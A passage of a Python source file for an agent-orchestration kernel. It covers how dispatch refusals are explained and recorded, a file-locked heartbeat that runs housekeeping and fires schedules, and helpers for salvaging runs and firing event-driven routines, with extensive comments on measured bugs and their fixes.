        """Finish a refusal sentence, naming the circuit breaker ONLY IF IT HELD THIS BODY.

        `backed_off()` is the ESTATE's gated set, not this employee's, so the arm that used to
        live here fired whenever ANY subject anywhere was gated: MEASURED LIVE 2026-11-24, 37
        subjects holding 244 tasks made 336 refusals in 30 minutes all read "the only work it
        could claim is held by the circuit breaker", naming nine probation and paused employees,
        while 439 tasks were claimable once the gates were subtracted. The sentence sent an
        operator to the breaker for a refusal the breaker had not caused.

        The narrow question is the one `_claimable_for` already answers for the wake arm: is
        there a ready task in this employee's stages that is NOT held? If there is, the gate did
        not refuse this dispatch and must not be named as though it had.
        """
        backed_now = set(self.backed_off())
        # THE NARROW QUESTION IS `_gate_holding_this_body`'s, NOT THIS FUNCTION'S. It compares the
        # with-gates answer against the without-gates one and returns the modes only when the gate
        # is what removed this body's work; `_refusal_reason` asks it the same question with the
        # same stage, so the two arms cannot disagree about whether a gate was the cause.
        gated_now = self._gate_holding_this_body(employee_id, stage, backed_now)
        narrowed = self._claimable_for(employee_id, stage, backed_now)
        if gated_now:
            if "circuit breaker" not in why:
                return ("the only work it could claim is held by the circuit breaker "
                        f"({', '.join(sorted(gated_now))})")
            return why
        if not narrowed:
            # SAY WHETHER THE BREAKER WAS EVEN IN THE ROOM. This branch is reached whenever the
            # employee's own queue held nothing claimable -- which is usually just an empty queue --
            # and it hardcoded "once the circuit breaker's holds are subtracted" whether or not any
            # subject was gated. With 57 gates on the live estate the phrase was usually true by
            # accident, and with none gated it asserted a hold nobody made. MEASURED 2026-11-24 by
            # the autonomy-pack reviewer, then reproduced synthetically: an employee with no claimable
            # work and an estate with ZERO gates was told no ready stage was free "once the circuit
            # breaker's holds are subtracted". An unactionable cause for an actionable emptiness sends
            # the operator to the breaker to fix something the breaker did not do.
            # AND DO NOT NAME THE BREAKER WHEN IT HOLDS NOTHING. A sentence that says
            # "nothing is breaker-held right now" still tells the reader to go look at the breaker.
            # The empty queue is the whole finding; say only that.
            return (f"{why}; no ready {stage or 'requested'} stage is free for this employee")
        return why

    def _refusal_reason(self, emp: dict, employee_id: str, stage: str | None = None) -> str:
        """WHY a dispatch found nothing -- in words, naming the cause.

        Four different refusals used to print one line, and the reader could not tell a
        department starved of BUDGET from one starved of WORK -- which need opposite
        responses. Measured 2026-11-12: `oss-growth` was over its daily cap and could claim
        nothing, and the instance said `nothing to do for emp_...`, the same line it prints
        when there is genuinely no work.

        The causes are already computed a few lines above every claim, so naming them costs
        one function and one line per cause.

        `stage` IS WHAT MAKES THE BREAKER QUESTION DECIDABLE. Without it this arm asked
        `_gated_modes` -- "does a gate exist anywhere" -- and inverted the answer: `if backed and
        not modes` appended the LADDER sentence only when NO gate existed, and appended NOTHING
        when one did, so a body a gate was holding was told "no claimable work". MEASURED
        2026-11-25: three guards that predate `c82f2c2` were red on the pristine tree for exactly
        this -- `test_a_breaker_gate_is_named_in_the_refusal`, `test_the_mode_is_named_not_just_the_word`,
        `test_unlimited_leaves_the_refusal_naming_the_mode` -- each got "no claimable work" where a
        gate with a mode was holding the work. `c82f2c2` moved the naming into `_refusal_sentence`
        and left the guards of the old contract red.
        """
        why = []
        if emp["dept_id"] in set(self.over_budget()):
            cap = self.budget(emp["dept"])
            use = self.budget_usage(emp["dept_id"])
            attempts = cap.get("max_runs_per_dept_per_day") or 0
            results = cap.get("max_results_per_dept_per_day") or attempts
            # NAME THE NUMBER THAT REFUSED. A refusal that says "over its daily run cap (3 of
            # 3)" when the 3 were three crashes and no work was delivered is a sentence that
            # points at the wrong lever: the operator would raise the cap, and the right move
            # was to fix the crash.
            if results and use["results_last_24h"] >= results:
                why.append(f"{emp['dept']} has delivered its allowance for the day "
                           f"({use['results_last_24h']} of {results} results)")
            if attempts and use["runs_last_24h"] >= attempts:
                why.append(f"{emp['dept']} has used its daily attempt ceiling "
                           f"({use['runs_last_24h']} of {attempts} runs started)")
        if emp["dept_id"] in set(self.smoke_blocked()):
            why.append(f"{emp['dept']}'s smoke checks are failing")
        backed = set(self.backed_off())
        # THE GATE IS NAMED HERE, WITH ITS MODE, AND ONLY WHEN IT HELD THIS BODY. The arm used to
        # read `if backed and not self._gated_modes(backed)`, which is the LADDER's condition: it
        # fired only when no gate existed at all, so the commonest refusal on a gated estate --
        # a body whose only work is gated -- got the fallback sentence and named no cause. The
        # decision is `_gate_holding_this_body`'s, the same one `_refusal_sentence` uses, so the
        # two arms cannot disagree; this one needs the stage to ask it, which is why the parameter
        # exists. MEASURED 2026-11-25: 'no claimable work' where the gate held `template:tpl_x` at
        # `execute` with mode `efficacy`.
        held = self._gate_holding_this_body(employee_id, stage, backed)
        if held:
            why.append("the only work it could claim is held by the circuit breaker "
                       f"({', '.join(sorted(held))})")
        elif backed and self.work.breaker is None:
            # AND ONLY WHEN THE LADDER IS THE SOURCE. With the breaker armed `backed_off()` returns
            # `gated_task_ids` and the ladder is never consulted, so a non-empty `backed` whose
            # gates are not this body's cause means "the gates hold work, none of it yours" --
            # calling that "backing off after repeated failures" names a mechanism that did not run.
            why.append("the work it could claim is backing off after repeated failures")
        if not why:
            running = self.wconn.execute(
                "SELECT count(*) FROM runs WHERE employee_id=? AND status='running'",
                (employee_id,)).fetchone()[0]
            if running >= (emp["max_concurrency"] or 1):
                why.append(f"it already has {running} run(s) in flight "
                           f"(max {emp['max_concurrency']})")
        return "; ".join(why) or "no claimable work"

    def dispatch(self, employee_id: str, stage: str | None = None, task_id: str | None = None,
                 dispatch_id: str | None = None) -> dict | None:
        emp = self.org.employee(employee_id)
        # The ledger's promise is "the outcome of every dispatch is a ROW". The background path
        # honours it -- `_spawn_dispatch` calls `begin_dispatch` and hands the id to the child
        # that fills in the outcome -- but the FOREGROUND path called `dispatch()` with no id,
        # and `record_dispatch(None, ...)` returns at its first line: **no row at all**, not even
        # a refusal. So `holon tick --foreground` -- the path a person runs by hand when the
        # instance is stuck, and the path every test takes -- left `holon dispatches` empty, the
        # doctor's `dispatch.dead` check with nothing to see, and the AOS liveness check with no
        # `last_run`, exactly when a person asked "what are the agents doing?" by hand. The row is
        # created here, so the ledger's completeness stops depending on which path the tick took.
        if not dispatch_id:
            dispatch_id = self.begin_dispatch(None, employee_id, stage)
        try:
            return self._dispatch(emp, employee_id, stage, task_id, dispatch_id)
        except Exception as e:
            # A dispatch that DIES is a row whose outcome says so, whatever path it took: the
            # heartbeat's own crash handler writes it for the background path, and this is the
            # same promise for the foreground one.
            self.record_dispatch(dispatch_id, "crashed", f"{type(e).__name__}: {e}")
            raise

    def _dispatch(self, emp: dict, employee_id: str, stage: str | None, task_id: str | None,
                  dispatch_id: str) -> dict | None:
        # A WAKE honours the BACKOFF. Measured 2026-11-12: the backoff gated the script lane
        # (this file's tick) and a board view, but NOT the wake path — so a body woken every
        # fifteen minutes re-claimed the same failing task immediately, and one task carried
        # FIFTEEN runs while the schedule looked healthy. A stage whose runs keep failing waits
        # 10 minutes, then 20, then 40; a wake that ignores that wait is not a wake, it is a
        # retry loop with a clock on it.
        if task_id is None:
            backed = set(self.backed_off())
            if backed and not self._claimable_for(employee_id, stage, backed):
                # THE SAME TWO HELPERS THE CLAIM ARM USES, IN THE SAME ORDER. This arm built its own
                # sentence from `_gated_modes` alone, so it named the breaker whenever ANY subject
                # anywhere was gated -- MEASURED LIVE 2026-11-24, 5,335 refusals told a body woken
                # for a GATED subject to "wait longer", and the mirror error survived here after the
                # claim arm was fixed: a gate on another body's work was named as this body's cause.
                # `_refusal_reason` then `_refusal_sentence` is one decision with one narrow
                # question, and both arms now call it. Two paths, one sentence: the shape that has
                # produced most of this ledger's defects.
                why = self._refusal_reason(emp, employee_id, stage)
                why = self._refusal_sentence(emp, employee_id, stage, why)
                self.record_dispatch(dispatch_id, "refused", why)
                return {"stage": stage, "dispatched": False, "why": why}
        # checked inside the claim's transaction: two wakes due in one tick must not both start
        claimed = self.claim(stage, employee_id, emp["driver"], task_id, max_running=emp["max_concurrency"])
        if claimed is None:
            # A REFUSAL IS A REFUSAL, not a silence. `None` reads as "the dispatch did not
            # happen", which is the same as "the dispatch found nothing" -- and neither of
            # them is what happened.
            why = self._refusal_reason(emp, employee_id, stage)
            # NAME THE RIGHT CAUSE -- in one helper, so the rule is testable without arranging a
            # whole tick. See `_refusal_sentence`.
            why = self._refusal_sentence(emp, employee_id, stage, why)
            self.record_dispatch(dispatch_id, "refused", why)
            return {"stage": stage, "dispatched": False, "why": why}
        # The outcome is recorded BEFORE the body runs: a dispatch that dies inside the harness
        # still has a row saying it claimed work, so the doctor can tell "it never started" from
        # "it started and the body took it down".
        self.record_dispatch(dispatch_id, "dispatched", None, claimed.run["id"])
        return self.run_driver(claimed, emp["driver"])

    def tick(self, foreground: bool = False) -> dict:
        """Idempotent heartbeat; call it from any timer (systemd, cron, a harness scheduler).

        Serialized across processes. CONTRACT.md §5 names two invokers (the systemd timer and a
        gateway's clock organ) and the liveness stamp is explicitly best-effort, so
        two overlapping ticks could both sweep leases and fire schedules — duplicate side
        effects on a live instance, exactly what the single-writer rule exists to prevent. A
        tick that finds the lock held returns `{"busy": True}` without raising: the next timer
        fires in two minutes and a skipped tick is normal, not an error. A home that cannot
        create the lock file (read-only) still ticks — best-effort by contract, like the
        stamp itself.
        """
        import fcntl
        lock_path = self.home.root / ".tick.lock"
        try:
            lock_fd = os.open(lock_path, os.O_RDWR | os.O_CREAT, 0o600)
        except OSError:
            lock_fd = None
        if lock_fd is not None:
            try:
                fcntl.flock(lock_fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
            except OSError:
                os.close(lock_fd)
                return {"busy": True, "swept": [], "orphaned": 0, "triggered": 0, "fired": [],
                        "notified": 0, "delivered": 0, "salvaged": 0, "trigger_failures": []}
        try:
            return self._tick_locked(foreground)
        finally:
            if lock_fd is not None:
                try:
                    fcntl.flock(lock_fd, fcntl.LOCK_UN)
                except OSError:
                    pass
                os.close(lock_fd)

    def _tick_locked(self, foreground: bool = False) -> dict:
        # The body, under the lock. `_tick_locked` exists so `tick` reads as one policy (lock,
        # run, release) and the heartbeat's work stays a plain method the tests call directly.
        salvaged = self._salvage()
        # The adopted estate, observed on the same heartbeat that observes everything else. It had no
        # automatic caller at all — `reconcile` was a manual command — so every adopted row went stale
        # an hour after anyone last ran it and the doctor's `automation.unseen` fired on every tick.
        # Best-effort by contract: a probe that cannot run must not take the heartbeat with it.
        try:
            from holon.execution import automations
            automations.reconcile_if_due(self)
        except Exception:
            pass
        # THE QUALITY DOSSIER, ON THE SAME HEARTBEAT -- the third mechanism this session found with
        # no automatic caller. `dossier.build` is tested, `Lifecycle.set_dossier` is written, and the
        # only caller was `holon lifecycle dossier`, once per automation, by hand. Measured live
        # 2026-11-23: **0 of 125 automations had one.** Objective 2's whole point is that the
        # load-bearing parts of a dossier are what the automation actually WROTE, measured rather
        # than declared -- and a dossier nobody generates measures nothing.
        #
        # Bounded: a few per tick, so a 125-row estate is covered over minutes rather than in one
        # long stall, and `last_tick`'s liveness stamp is never the thing that pays for it.
        try:
            # `refresh_probed=True`: the sweep visits attached-but-UNPROVED rows as well, so a
            # dossier that could not be proved when it was attached is re-read once the automation's
            # own runs have supplied the evidence. Measured live 2026-11-23: 125 dossiers, 0 proved,
            # 0 in production -- the gate was right and the estate was stuck, because the only
            # producer of `probed=1` was a CLI command nothing calls. A flag written once and never
            # revisited is a fact that decays in place.
            self._sweep_dossiers(limit=int(self.config["healing"].get("dossier_per_tick") or 2),
                                 refresh_probed=True)
        except Exception:
            pass
        # THE FAILURE-CLASS SWEEP, ON THE SAME HEARTBEAT. `classify_failures` fills the class on
        # runs that ended before the rule existed, and it had NO CALLER ANYWHERE outside its tests
        # -- so 336 runs on the live estate stayed in the unexplained bucket, the window reported
        # them as silent failures, and the fix was already written and tested and never ran.
        # This is `reconcile_if_due`'s precedent exactly: a documented mechanism with no reader.
        #
        # Best-effort by contract: a sweep that cannot finish must not take the heartbeat with it.
        #
        # AND A CADENCE, NOT A PER-TICK RUN. The sweep reads every candidate run's log -- a file
        # read inside the write transaction -- so its cost is the candidate population, and that
        # population is a function of the classifier's COVERAGE rather than of the estate's size:
        # measured 2026-11-25, 24 candidates on an instance with 969 failures, because 977 of 1,001
        # runs are already named. Should coverage regress, the population grows with it, and a
        # 600-candidate scratch instance measured 19.2 s of identical work with the write lock held
        # -- which starves every CLI invocation that needs the same file. The `evidence` term keeps
        # the fixed point from re-reading settled rows, but nothing bounds the UNSETTLED ones, so
        # the cadence is what does. 30 minutes matches `doctor_every_min` and `lint_every_min`, and
        # 0 = off (the ledger stays readable with `holon run show`).
        every = int(self.config["cadence"].get("failure_sweep_every_min", 30) or 0)
        last = self._setting("failure_sweep_ts")
        if every and not (last and last > (datetime.now(timezone.utc)
                                           - timedelta(minutes=every)).strftime(
                                               "%Y-%m-%dT%H:%M:%S.%fZ")):
            with write_txn(self.wconn):
                self.wconn.execute("INSERT OR REPLACE INTO settings VALUES ('failure_sweep_ts', ?)",
                                   (now(),))
            # Best-effort by contract: a sweep that cannot finish must not take the heartbeat with it.
            try:
                self.work.classify_failures()
            except Exception:
                pass
        # THE DREAM PASS, ON THE SAME HEARTBEAT -- the fourth mechanism this session found with no
        # automatic caller. `[dream] enabled` was documented as "the only key that decides whether
        # the LOOP runs it at all", and no loop ran it: `Dream.run` was reachable only from
        # `holon dream run`, by hand. The leased engine, the lease-reclaim sweep and the mutation
        # gates were all built, tested and never fired on their own.
        #
        # Off by default, and the default holds: a pass that wrote to memory unattended is exactly
        # what `auto_commit` exists to gate, and the heartbeat imports the working tree. `reclaim_stale`
        # runs whenever the dream is enabled at all, because a lease nobody clears is a row stuck in
        # `running` forever whether or not the pass is on.
        dream_report = None
        try:
            dream_report = self._dream_if_due()
        except Exception:
            pass
        # N-1: THE PRE-CHAIN HOUSEKEEPING IS FAULT-ISOLATED, like the `triggers()` chain below.
        # `sweep_leases`, `breaker.revert_stale_probes` and `sweep_orphans` run BEFORE the chain,
        # and until 2026-11-23 they were unguarded: a single raising row -- measured live, a stale
        # `automation_gates` CHECK that made `revert_stale_probes` raise `IntegrityError` -- aborted
        # the WHOLE tick. Lease reclamation, dispatch, due-schedule firing, retros, the backup and
        # the liveness stamp all stopped for two days, and `holon-tick.service` crash-looped. The
        # steps the chain never reached took the engine down with them. Each housekeeping step now
        # gets the chain's own boundary: contained, recorded in `degraded` (never a silent `pass`,
        # which is the dead-letter self-heal Hydrogen's audit named), and opened as an incident --
        # but the tick still sweeps, dispatches, fires schedules, and stamps liveness.
        degraded: list[dict] = []

        def _housekeep(name: str, fn):
            try:
                return fn()
            except Exception as e:  # one bad housekeeping step must not end the heartbeat
                degraded.append({"step": name, "error": f"{type(e).__name__}: {e}"})
                try:
                    self._incident(f"Incident: the {name} housekeeping step failed",
                                   f"`{name}` raised {type(e).__name__}: {e}\n\nEvery later step in "
                                   f"the tick still ran -- the heartbeat is fault-isolated -- but this "
                                   f"one did nothing this tick. The traceback is in the journal for the "
                                   f"heartbeat unit.")
                except Exception:               # an incident path that fails is not worth dying for
                    pass
                return None

        swept = _housekeep("sweep_leases", self.work.sweep_leases) or []
        # The routine right after the one that ends runs: a reservation whose run is
        # gone is the same kind of orphan, and the same sweep window is the right one.
        _housekeep("budget_reconcile", self._reconcile_budget_orphans)
        _housekeep("worktree_cleanup", self._cleanup_stale_worktrees)
        # A PROBE THAT NEVER RAN MUST GO BACK TO `gated`, or a release silently becomes a free pass:
        # `release` moves a subject to `probing` so it gets ONE run, and if that run never happens
        # the subject would sit ungated forever. The heartbeat is the only thing that runs often
        # enough to notice.
        if self.work.breaker is not None:
            _housekeep("revert_stale_probes", self.work.breaker.revert_stale_probes)
        # BEFORE anything claims: a stage whose work is already closed can never land, and a
        # board that offers it wastes a dispatch and a body's run. Measured live 2026-11-14:
        # 883 of 2,106 ready stages were orphaned this way.
        orphaned = _housekeep("sweep_orphans", self.work.sweep_orphans) or []
        # IG-3: CLOSE THE DISPATCHES THAT DIED BEFORE THEY CLAIMED. A child killed on the way to
        # `claim` (OOM, SIGKILL, a crash in the interpreter) leaves a `finished_at IS NULL` row
        # forever; the reaper closes each as `crashed` through the same path a death-report uses, so
        # the dead count stops growing and the breaker sees it. Fault-isolated like every housekeeping
        # step: a reap that raises is named in `degraded`, never takes the tick with it.
        _housekeep("reap_dead_dispatches", self._reap_dead_dispatches)
        triggered = self.triggers(swept)
        notified = self.notify()
        delivered = self._deliver()
        fired = []
        # Read ONCE, here, so both the schedule loop and the script sweep below honour the same
        # number. Recomputing it per loop is how a bound came to apply to one lane and not the
        # other -- and a bound that binds one lane is a bound an operator cannot reason about.
        spawn_cap = self.script_spawn_cap()
        spawned = 0
        for s in self.schedules.take_due():
            # THE SPAWN CEILING IS READ ONCE, FROM THE SHARED READER. A bound the tick recomputes
            # is a bound that can disagree with what the reader reports -- and the first version of
            # this feature had exactly that: a tested `script_spawn_cap()` the tick ignored, so the
            # cap was 8 on paper and unbounded in fact.
            retired_refs = set(self._retired_automations())
            # A RETIRED OR PROPOSED AUTOMATION DOES NOT FIRE, and the tick SAYS so. `retired` is
            # the state whose only behaviour is not running; a `proposed` one is declared and
            # untested, waiting on the Chair's flip. Silently skipping either reads as "nothing was
            # due", which is the same silence the rest of this record exists to remove.
            if s["id"] in retired_refs:
                # NAME THE STATE rather than guessing. "Retired" and "proposed" are different
                # facts with different remedies -- one is withdrawn, the other is waiting on the
                # Chair's flip -- and a report that calls both "retired" sends an operator looking
                # for a withdrawal that never happened.
                st = "retired"
                for kind in vocab.AUTOMATION_KINDS:
                    try:
                        got = self.lifecycle.state_of(kind, s["id"])
                    except Exception:
                        got = None
                    if got:
                        st = got
                        break
                fired.append({"schedule": s["id"], st: True})
                self.schedules.record_outcome(s["id"], True)
                continue
            # A GATED SCHEDULE DOES NOT FIRE. The breaker stops a subject by subject; a schedule
            # whose operation is gated must not be dispatched again on the next tick.
            if self.schedule_gated(s["id"]):
                fired.append({"schedule": s["id"], "gated": True})
                self.schedules.record_outcome(s["id"], True)
                continue
            if s["kind"] == "recurring":
                # THE RECURRING BRANCH IS GUARDED LIKE THE WAKE BRANCH, and it was the only one
                # that was not. `_fire_recurring` resolves a plan and its parent work through
                # `work.get`, which raises `NotFound` on a missing row — so one malformed schedule
                # row aborted `tick()` for EVERY later schedule, and `take_due` had already
                # advanced their `next_run_at` in its own transaction, so those windows were gone
                # with no row saying so. Measured while red-teaming this design: the wake branch
                # has had this guard since the dispatch ledger, and the branch above it never did.
                if spawn_cap and spawned >= spawn_cap:
                    # The window stays DUE: `take_due` advanced it, and a cap that consumed the
                    # window would silently drop the firing rather than defer it.
                    fired.append({"schedule": s["id"], "deferred": "script spawn cap"})
                    continue
                try:
                    out = self._fire_recurring(s)
                    spawned += 1
                    fired.append(out)
                except Exception as e:  # one bad row must not end the organization's heartbeat
                    self.schedules.record_outcome(s["id"], False)
                    fired.append({"schedule": s["id"], "error": str(e)})
                continue
            if foreground:
                # A WAKE WHOSE EMPLOYEE CANNOT CLAIM IS SKIPPED, NOT CRASHED INTO. The wake path
                # called `dispatch` with no check at all, and `claim` raises `TransitionError` for
                # an employee who cannot claim -- so every wake for a paused or retired employee
                # ended as a CRASHED dispatch. MEASURED LIVE 2026-11-24: **27 enabled schedules**
                # pointed at employees who could not claim, two of them on a 15-minute cron, so the
                # estate was manufacturing a crash every fifteen minutes and `dispatch.crashed` was
                # an error on the doctor's board.
                #
                # AND THE CHECK ASKS THE CLAIM RATHER THAN RESTATING IT. The first version wrote
                # `status != 'active'` here, which is a SECOND list of who may claim: `claimant` --
                # the one gate that raises -- has accepted `('active','probation')` since P1.5, so
                # the arm skipped 25 probation employees whose wakes would have run. A probation head
                # is an ELIGIBLE APPROVER (`resolve_approver` admits probation) whose approvals could
                # therefore never be dispatched: the row was minted to a body the wake would not
                # wake, with no message and no reminder. Hydrogen's round-4 review named it the
                # probation split-brain. The 25 were also misdiagnosed: `Kernel.claim` raises "has
                # no role that performs the '<stage>' stage" for a role mismatch, which is a
                # different `TransitionError` than a status refusal.
                try:
                    self.claimant(s["employee_id"])
                    _cannot = None
                except TransitionError as e:
                    _cannot = str(e)
                if _cannot is not None:
                    _did = self.begin_dispatch(None, s["employee_id"], s["stage"])
                    self.record_dispatch(
                        _did, "refused",
                        f"{_cannot}; this employee cannot claim work, so the wake "
                        f"was skipped (set them active, or disable the schedule)")
                    # AND THE SKIP IS RECORDED WHERE `schedule.skipping` CAN SEE IT. A refusal row
                    # in `dispatches` is a fact about one firing; the doctor's rule counts `skipped:`
                    # EVENTS on the schedule. Without this line a wake refused every fifteen minutes
                    # for days is invisible to the one check that exists to notice -- measured
                    # 2026-11-24, 73 schedules refused 108 times each in 24 hours while the estate
                    # recorded 27 skipped events in total, and the doctor reported 5 rows.
                    self.work._event("schedule", s["id"], None, None,
                                     f"skipped: the wake for employee {s['employee_id']} was "
                                     f"refused ({_cannot})",
                                     actor="kernel")
                    self.schedules.record_outcome(s["id"], True)
                    fired.append({"schedule": s["id"], "skipped": _cannot})
                    continue
                try:
                    res = self.dispatch(s["employee_id"], s["stage"])
                    # A REFUSAL IS NOT A DISPATCH, and the two are not the same kind of thing.
                    #
                    # The SCHEDULE'S outcome stays a success: the wake ran, and the dispatch
                    # answered. A refusal is a normal answer -- over its ceiling, backing off,
                    # smoke-blocked, at its concurrency cap -- and `failure_streak` is what
                    # opens an incident ("schedule X keeps failing"), so charging a budget
                    # pause to it would open an incident against a wake that did nothing
                    # wrong. A schedule that really failed is the CLI's except path, which
                    # records the failure.
                    self.schedules.record_outcome(s["id"], True)
                    # The TICK'S REPORT reads the field the dispatch set, not the shape of the
                    # return value: `bool(res)` read a refusal -- a dict, and a dict is
                    # truthy -- as "the dispatch happened", so the heartbeat's own record of
                    # what it did counted every refusal as work.
                    #
                    # The ABSENCE of the marker means a dispatch: a refusal says
                    # `dispatched: False` explicitly, and a dispatch returns the run's own
                    # dict, which has no such field. So the default is True.
                    out = {"schedule": s["id"], "dispatched": bool((res or {}).get("dispatched", True))}
                    if not out["dispatched"]:
                        out["why"] = (res or {}).get("why")
                        # Same reason as the inactive-employee branch: a refusal the doctor cannot
                        # see is a stall the board reports as healthy. MEASURED 2026-11-24: the
                        # breaker alone accounted for 4811 of 6960 refusals in 24 hours, spread over
                        # 73 schedules at exactly 108 firings each -- every fifteen minutes, all day
                        # -- and not one of them reached `schedule.skipping`, because that rule
                        # counts `skipped:` events and only the clock-gap path wrote them.
                        self.work._event("schedule", s["id"], None, None,
                                         f"skipped: {(res or {}).get('why') or 'the dispatch was refused'}",
                                         actor="kernel")
                    fired.append(out)
                except Exception as e:  # one failing employee must not stop the organization's heartbeat
                    self.schedules.record_outcome(s["id"], False)
                    fired.append({"schedule": s["id"], "error": str(e)})
            else:
                self._spawn_dispatch(s["employee_id"], s["stage"], s["id"])
                fired.append({"schedule": s["id"], "spawned": True})
        for wid in self.held_checks():  # results an agent handed in itself, whose dispatcher did not finish them
            if foreground:
                fired.append({"post_execute": wid, **{k: v for k, v in self.post_execute(wid).items() if k != "work"}})
            else:
                self._spawn([sys.executable, "-m", "holon", "--home", str(self.home.root), "post-execute", wid])
                fired.append({"post_execute": wid, "spawned": True})
        # THE SCRIPT SWEEP HONOURS THE SPAWN BOUND, and the bound counts SCRIPT STAGES. This is
        # the sweep that spends them -- the recurring branch above can only reach a script stage
        # through a plan, and an instance that declares the bound must have it enforced where the
        # spawning actually happens.
        deferred_scripts = []
        for (sid,) in self.wconn.execute("SELECT id FROM tasks WHERE status='ready' AND stage='execute' AND "
                                         "lane='script' ORDER BY priority, created_at").fetchall():
            if sid in self.backed_off():
                continue
            if spawn_cap and spawned >= spawn_cap:
                # The stage stays READY: it is deferred, not consumed. A cap that ran the stage
                # out of existence would silently drop work rather than hold it for the next tick.
                deferred_scripts.append(sid)
                continue
            if foreground:
                res = self.run_script(sid)
                # COUNT WHAT WAS CLAIMED, NOT WHAT WAS OFFERED. `run_script` returns None when the
                # department ceiling refuses the claim -- and incrementing on a refusal let the
                # bound run past its own number while reporting every refused stage as work.
                if res is None:
                    fired.append({"script": sid, "claimed": False})
                    continue
                spawned += 1
                fired.append({"script": sid, "work": (res or {}).get("work", {}).get("status")})
            else:
                self._spawn([sys.executable, "-m", "holon", "--home", str(self.home.root), "run-script", sid])
                spawned += 1
                fired.append({"script": sid, "spawned": True})
        # The heartbeat's liveness stamp: the last successful tick's unix seconds, at
        # .clock/last_tick — the file the gateway's clock organ and the kernel's own
        # timer both write, and the doctor's heartbeat.stale check reads. Best-effort by
        # contract (organs.rs): a tick that cannot write it still did its work.
        try:
            clock_dir = self.home.root / ".clock"
            clock_dir.mkdir(exist_ok=True)
            (clock_dir / "last_tick").write_text(str(int(datetime.now(timezone.utc).timestamp())))
        except OSError:
            pass
        return {"swept": swept, "orphaned": len(orphaned), "triggered": triggered, "fired": fired, "notified": notified, "delivered": delivered,
                # N-1: WHAT THE TICK COULD NOT DO THIS PASS. A housekeeping step that raised is
                # contained and named here (and opened as an incident), so a degraded heartbeat is
                # visible rather than silent -- the dead-letter self-heal the audit named.
                "degraded": degraded,
                # A TICK THAT RAN OUT OF ROOM SAYS SO. Before, `fired` held only the ones it
                # reached and nothing said there were more -- a drained board and a full one read
                # the same, which is the silence this whole record is about.
                "script_deferred": len(deferred_scripts),
                "salvaged": salvaged,
                # WHETHER THE DREAM RAN, AND WHAT IT FOUND. The pass had no automatic caller, so
                # the tick is now the caller -- and a caller whose work is invisible is the silence
                # the loop kept being measured by. None when it is off or found nothing to do.
                "dream": dream_report,
                # how many feedback loops RAISED. The summary line said how many fired and never
                # whether any had stopped: a tick with every loop broken read the same as a clean one.
                "trigger_failures": list(getattr(self, "_trigger_failures", []))}

    def _salvage(self) -> list[str]:
        """A run whose lease expired but whose agent wrote its result (its dispatcher died after the harness
        finished): the result is handed in instead of counting the run as failed and doing the work again."""
        out = []
        for (rid,) in self.wconn.execute("SELECT id FROM runs WHERE status='running' AND lease_until<?",
                                         (now(),)).fetchall():
            try:
                if isolation.read_agent_file(self.home.run_dir(rid) / "result.json") is None:
                    continue
                self.submit(rid, defer=True)
            except (isolation.IsolationError, TransitionError, ValueError):
                continue
            with write_txn(self.wconn):
                self.work._event("run", rid, None, None, "salvaged: its result was on disk when its lease expired",
                                 actor="kernel")
            out.append(rid)
        return out

    def fire_routine(self, schedule_id: str, payload: str | None = None) -> dict:
        """H7: fire an event operation once per cooldown. The runtime that saw a matching event calls
        this (a gateway, a webhook receiver — `holon operation fire`); Holon never matches events
        itself. The payload rides on the firing's work as a message, where the executor's brief shows
        it. Cooldown first, then the same skip-if-open guard a cron firing has.

        THE COOLDOWN IS ONE TRANSACTION, NOT A CHECK AND A WRITE. It read `next_run_at`, decided the
        cooldown had passed, and then called `arm_cooldown`, which opens its OWN transaction --
        neither the read nor the arming UPDATE was guarded, and this path is not under `.tick.lock`
        (only `tick()` takes it). Two overlapping `holon operation fire` calls -- a webhook receiver
        plus a CLI invocation -- both passed the check and both fired, so one event opened two works.
        `take_due` already does this correctly inside `write_txn`; this path now matches it, and the
        schedule is RE-READ inside the transaction so the value tested is the value written against.
        """
        with write_txn(self.wconn):
            s = self.schedules.get(schedule_id)
            if not s["event"]:
                raise TransitionError(
                    f"schedule {schedule_id} has no event; a cron schedule fires on its clock")
            if not s["enabled"]:
                return {"schedule": schedule_id, "skipped": "disabled"}
            if s["next_run_at"] and s["next_run_at"] > now():
                return {"schedule": schedule_id, "skipped": f"cooldown until {s['next_run_at']}"}
            # the arming UPDATE is guarded on the value just tested, so the loser of a race writes
            # nothing and the winner's cooldown stands
            armed = self.schedules.arm_cooldown(
                schedule_id, int(self.config.get("events", {}).get("cooldown_s", 300)),
                expected_next_run_at=s["next_run_at"])
            if not armed:
                return {"schedule": schedule_id,
                        "skipped": "another firing armed the cooldown first"}
        out = self._fire_recurring(s)
        wid = out.get("recurring_work")
        if wid and payload:
            self.work.post_message("event", f"work:{wid}", f"{s['event']}\n{payload}", task_id=wid)
        return out

    def _command_resolves(self, cmd: str) -> bool:
        """Does this command resolve on this machine? The module-level rule, kept as a method
        because `_fire_recurring` and `run_script` both call it on the kernel."""
        return command_resolves(cmd)

    def _fire_recurring(self, s: dict) -> dict:
        """A fresh instance of the recurring plan, unless its work was cancelled (the schedule is turned off),
        its command no longer exists (same, with the reason), or the previous instance is still open (this
        firing is skipped, so slow work never piles up)."""
        plan = self.work.get(s["template_id"])
        source = self.work.get(plan["parent_id"])
        if source["status"] == "cancelled":
            self.schedules.set_enabled(s["id"], False)
            return {"schedule": s["id"], "disabled": f"its work {source['id']} was cancelled"}
        # THE PLAN ITSELF, NOT ONLY ITS PARENT. This checked `source['status']` and never the
        # plan's, so `holon task cancel <plan_id>` — cancelling the template while the operation's
        # work stayed open — left the schedule firing copies of a cancelled plan forever, with
        # every guard green. A cancelled template is the same fact as a cancelled work, one level
        # down, and it stops the schedule for the same reason.
        if plan["status"] == "cancelled":
            self.schedules.set_enabled(s["id"], False)
            return {"schedule": s["id"], "disabled": f"its plan {plan['id']} was cancelled"}
        # THE COMMAND MUST STILL EXIST. A schedule firing a command that is not there fails
        # on every tick and reports it as a run failure — which reads as "the work is
        # failing" when the truth is "the work is gone".
        #
        # AND THE APPROVAL MUST BE THERE — AND IT WAS NEVER ACTUALLY READ. This called
        # `approved_plan(s['template_id'])`, but `template_id` IS the plan task, and `approved_plan`
        # takes a WORK id (`stages(work_id, 'approve', 'done')`, then `needs(approve_id)` to reach the
        # plan). So it returned None on every call, `or {}` made `cmd` the empty string, and
        # `if cmd and ...` skipped the command gate — the pre-flight below was UNREACHABLE. The one
        # guard written to stop a dead command firing forever had never run.
        approved = self.work.approved_plan(source["id"])
        if approved is None:
            self.schedules.set_enabled(s["id"], False)
